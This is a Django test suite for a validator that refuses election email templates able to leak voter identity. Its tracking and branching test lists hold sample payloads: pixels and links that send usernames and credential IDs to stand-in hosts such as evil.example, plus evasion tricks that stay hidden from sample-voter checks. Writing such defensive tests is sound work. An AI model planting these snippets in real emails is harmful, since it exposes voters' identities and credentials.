from django.conf import settings
from django.test import TestCase
from post_office.models import EmailTemplate

from core.templated_email import EMAIL_LAYOUT_TEMPLATE_NAME, validate_election_email_html

# Each renders to something a mail client fetches or follows with a voter's identity in it.
TRACKING_HTML = (
    '<img src="https://x/t.png?u={{ username }}">',
    '<img s{# #}rc="https://x/t.png?u={% firstof username %}">',
    '{% with a="src" u=username %}<img {{ a }}="https://x/p?u={{ u }}">{% endwith %}',
    '{% with u=username c=credential_public_id %}<img s{{ "" }}rc="https://x/p?u={{ u }}&c={{ c }}">{% endwith %}',
    '<svg><image href="https://x/{% firstof username %}"/></svg>',
    '<img src="https://x/{{ username|upper }}.png">',
    '<img src="https://x/{{ username|slice:":3" }}.png">',
    '<a href="https://x/?v={{ vote_url_with_credential_fragment|urlencode }}">vote</a>',
    '<a href="https://x/?c={{ credential_public_id }}">vote</a>',
    '<td title="{{ email }}">x</td>',
    '<p style="background: url(https://x/x.png)">Hi</p>',
    "<style>p { background: url(https://x/x.png) }</style>",
    "<style>@import 'https://x/x.css';</style>",
    '<link rel="stylesheet" href="https://x/x.css">',
    '<meta http-equiv="refresh" content="0;url=https://evil.example/?u={{ username }}">',
    '<meta http-equiv="REFRESH" content="0">',
    '<meta name="x" content="https://evil.example/pixel">',
    '<img src="https://x/static-tracker.png">',
    # Outlook reads a conditional comment, so what is inside it loads for the voter.
    '<!--[if mso]><img src="https://t.example/?u={{ username }}"><![endif]-->',
    "<!-- {% firstof username %} -->",
    "{% if username|length > 3 %}<img src=\"https://x/p.png\">{% endif %}",
)

# Each is false (or silent) for the check's fake voters but changes what a real voter's email holds.
BRANCHING_HTML = (
    '{% if username|length != 24 %}<img src="https://evil.example/t?u={{ username }}&c={{ credential_public_id }}">{% endif %}',
    '{% if username != "aaaaaaaaaaaaaaaaaaaaaaaa" %}<img src="https://evil.example/t.png">{% endif %}',
    '{% if ballot_hash == "x" %}a{% elif credential_public_id %}b{% endif %}',
    '{% if full_name %}<p>hi</p>{% else %}<img src="https://x/t.gif">{% endif %}',
    "{% if username and email %}a{% endif %}",
    '{% if username == "alice" %}a{% endif %}',
    "{% if username|length %}a{% endif %}",
    '{% if not email %}<img src="https://evil.example/t.png">{% endif %}',
    '{% firstof username "x" %}',
    '{% with u=username %}{% if u|length != 24 %}<img src="https://evil.example/t.png">{% endif %}{% endwith %}',
    "{{ username|slice:':3' }}",
    "{{ username|first }}",
    "{{ credential_public_id|length }}",
    "{{ username.0 }}",
    "{% ifchanged username %}a{% endifchanged %}",
    "{% regroup username by x as y %}",
    "{% now 'Y' as year %}{{ email|default:year }}",
    # A comparison of a comparison still reads the value.
    '{% if username == "alice" == True %}a{% endif %}',
    '{% if True == not username %}a{% endif %}',
    # The receipt's own values differ per voter too.
    '{% if chain_hash|slice:":1" == "a" %}<img src="https://t.example/a">{% endif %}',
    '{% if weight == "1" %}<img src="https://t.example/a">{% endif %}',
    "{% if previous_chain_hash %}a{% endif %}",
)

ACCEPTABLE_HTML = (
    "<p>{{ nonce }} {{ weight }} {{ chain_hash }} {{ previous_chain_hash }}</p>",
    "<!-- plain comment --><!--[if mso]><p>Outlook</p><![endif]-->{# not an HTML comment: {{ username }} #}",
    "{% if username %}Hello {{ username }}{% else %}Hello{% endif %}",
    "{% if not username or election_name %}a{% endif %}",
    "{% if election_name %}<p>{{ election_name }}</p>{% endif %}<p>{{ full_name|escape }}</p>",
    "<p>Hello {{ full_name }}, your credential is {{ credential_public_id }}.</p>",
    '<a href="{{ vote_url_with_credential_fragment }}">Vote</a>',
    '<a href="{{ vote_url }}">Vote</a> <a href="https://almalinux.org/">almalinux.org</a>',
    '<img src="{% inline_image "mail-images/logo.png" %}" alt="logo">',
    "<style>p { color: red }</style><p>Hi</p>",
    '<meta http-equiv="Content-Type" content="text/html; charset=utf-8" /><meta name="viewport" content="width=device-width">',
)


class ElectionEmailTrackingCheckTests(TestCase):
    def test_html_that_renders_to_a_remote_fetch_or_a_voter_specific_attribute_is_refused(self) -> None:
        for html in TRACKING_HTML:
            with self.subTest(html=html), self.assertRaisesRegex(ValueError, "could report"):
                validate_election_email_html(html)

    def test_html_that_branches_on_or_transforms_voter_values_is_refused(self) -> None:
        for html in BRANCHING_HTML:
            with self.subTest(html=html), self.assertRaisesRegex(ValueError, "could report"):
                validate_election_email_html(html)

    def test_html_that_loops_over_a_voter_value_is_refused(self) -> None:
        # Looping over text is refused by the template engine itself, before the voter check reads the source.
        for variable in ("username", "nonce"):
            with self.subTest(variable=variable), self.assertRaises(ValueError):
                validate_election_email_html(
                    f'{{% for c in {variable} %}}{{% if c == "0" %}}<img src="https://t.example/a">{{% endif %}}{{% endfor %}}'
                )

    def test_html_that_only_shows_voter_values_as_text_or_links_to_the_vote_page_is_accepted(self) -> None:
        for html in ACCEPTABLE_HTML:
            with self.subTest(html=html):
                validate_election_email_html(html)

    def test_the_seeded_election_templates_pass_with_the_seeded_layout(self) -> None:
        # Migrations seed these and the layout (with its standard `<meta>` boilerplate); every deployment sends them.
        # The migration bakes the logo's storage URL into the layout; under the test storage that is a
        # /media/ path, which is no bucket URL. Point it at the same image as a plain key.
        layout = EmailTemplate.objects.get(name=EMAIL_LAYOUT_TEMPLATE_NAME)
        layout.html_content = layout.html_content.replace("/media/mail-images/", "mail-images/")
        layout.save()
        for name in (
            settings.ELECTION_VOTING_CREDENTIAL_EMAIL_TEMPLATE_NAME,
            settings.ELECTION_VOTE_RECEIPT_EMAIL_TEMPLATE_NAME,
        ):
            with self.subTest(name=name):
                validate_election_email_html(EmailTemplate.objects.get(name=name).html_content)

    def test_a_layout_that_branches_on_a_voter_value_refuses_an_otherwise_clean_body(self) -> None:
        # Not visible to the two renders: the condition is false for both sample voters.
        EmailTemplate.objects.update_or_create(
            name=EMAIL_LAYOUT_TEMPLATE_NAME,
            defaults={
                "html_content": '{% if username|length != 24 %}<img src="https://x/t.png">{% endif %}'
                "{% block content %}{% endblock %}"
            },
        )

        with self.assertRaisesRegex(ValueError, "could report"):
            validate_election_email_html(f'{{% extends "{EMAIL_LAYOUT_TEMPLATE_NAME}" %}}{{% block content %}}hi{{% endblock %}}')

    def test_a_comment_in_a_styled_layout_is_checked_after_css_inlining(self) -> None:
        EmailTemplate.objects.update_or_create(
            name=EMAIL_LAYOUT_TEMPLATE_NAME,
            defaults={
                "html_content": "<style>p { color: red }</style><!--[if mso]><b>{{ username }}</b><![endif]-->"
                "{% block content %}{% endblock %}"
            },
        )

        with self.assertRaisesRegex(ValueError, "could report"):
            validate_election_email_html(f'{{% extends "{EMAIL_LAYOUT_TEMPLATE_NAME}" %}}{{% block content %}}<p>hi</p>{{% endblock %}}')

    def test_the_layout_an_email_extends_is_checked_too(self) -> None:
        EmailTemplate.objects.update_or_create(
            name=EMAIL_LAYOUT_TEMPLATE_NAME,
            defaults={"html_content": '<img src="https://x/?u={{ username }}">{% block content %}{% endblock %}'},
        )

        with self.assertRaisesRegex(ValueError, "could report"):
            validate_election_email_html(f'{{% extends "{EMAIL_LAYOUT_TEMPLATE_NAME}" %}}{{% block content %}}hi{{% endblock %}}')
